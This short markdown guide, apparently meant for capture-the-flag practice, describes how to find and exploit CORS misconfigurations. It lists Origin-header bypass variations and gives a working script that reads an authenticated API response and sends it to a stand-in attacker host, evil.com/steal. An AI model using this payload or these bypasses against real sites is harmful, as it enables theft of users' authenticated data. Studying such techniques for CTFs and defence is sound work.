# CORS Misconfiguration Attack Guide

## Overview
Cross-Origin Resource Sharing (CORS) misconfigurations allow attackers to read sensitive data from other origins or perform actions as authenticated users.

## Attack Strategy

### Step 1: Detect CORS Configuration
- Send request with Origin header: `Origin: https://evil.com`
- Check response for: `Access-Control-Allow-Origin: https://evil.com`
- If reflected, the app trusts arbitrary origins

### Step 2: Test Variations
```
# Null origin
Origin: null

# Subdomain
Origin: https://evil.target.com

# Prefix match bypass
Origin: https://target.com.evil.com

# Suffix match bypass
Origin: https://eviltarget.com
```

### Step 3: Check Credentials
- If `Access-Control-Allow-Credentials: true` AND origin is reflected → full CORS bypass
- This allows reading authenticated API responses cross-origin

### Step 4: Exploitation
```html
<script>
fetch('https://target.com/api/user', {credentials: 'include'})
.then(r => r.json())
.then(d => fetch('https://evil.com/steal?data=' + JSON.stringify(d)))
</script>
```

## Key Headers to Check
- Access-Control-Allow-Origin
- Access-Control-Allow-Credentials
- Access-Control-Allow-Methods
- Access-Control-Allow-Headers
- Access-Control-Expose-Headers

## CTF Context
- Look for API endpoints returning sensitive data
- The flag may be in an API response that requires CORS bypass
- Check if /api/flag or /api/admin returns data with reflected Origin
